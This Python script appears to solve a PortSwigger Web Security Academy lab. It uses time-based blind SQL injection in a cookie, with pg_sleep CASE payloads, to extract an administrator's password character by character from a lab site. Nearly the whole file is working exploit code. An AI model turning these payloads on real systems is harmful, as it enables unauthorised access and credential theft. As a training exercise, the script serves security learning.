import requests

# Blind SQL injection with time delays (time-based)
# Platform: PortSwigger Web Security Academy
#
# How it works:
# The TrackingId cookie value goes into a SQL query on the server
# (PostgreSQL). By injecting a CASE expression that calls pg_sleep(2) only
# when a condition is true, we can tell TRUE from FALSE purely by measuring
# how long the response takes — no visible text or error difference needed.

TARGET_URL = "https://YOUR-LAB-ID.web-security-academy.net/filter?category=Gifts"
TRACKING_ID = "YOUR-TRACKING-ID"
SESSION_COOKIE = "YOUR-SESSION-COOKIE"

characters = 'abcdefghijklmnopqrstuvwxyz1234567890'


def get_length():
    for i in range(1, 101):
        cookie = {'TrackingId': TRACKING_ID, 'session': SESSION_COOKIE}
        payload = (
            f"'|| CASE WHEN (LENGTH((select password from users where "
            f"username='administrator'))={i}) THEN pg_sleep(2) ELSE pg_sleep(0) END||'"
        )
        cookie['TrackingId'] = cookie['TrackingId'] + payload
        r = requests.get(TARGET_URL, cookies=cookie)
        if r.elapsed.total_seconds() > 2:
            return i


def get_data(length):
    temp = ""
    for i in range(1, length + 1):
        for char in characters:
            cookie = {'TrackingId': TRACKING_ID, 'session': SESSION_COOKIE}
            payload = (
                f"'|| CASE WHEN (SUBSTR((select password from users where "
                f"username='administrator'), {i}, 1) = '{char}') THEN pg_sleep(2) "
                f"ELSE pg_sleep(0) END||'"
            )
            cookie['TrackingId'] = cookie['TrackingId'] + payload
            r = requests.get(TARGET_URL, cookies=cookie)
            if r.elapsed.total_seconds() > 2:
                temp += char
                print(f"Progress: {temp}")
                break
    return temp


if __name__ == "__main__":
    length = get_length()
    print(f"Password length: {length}")
    print("Dumping data... please be patient.")
    data = get_data(length)
    print(f"Got it: {data}")
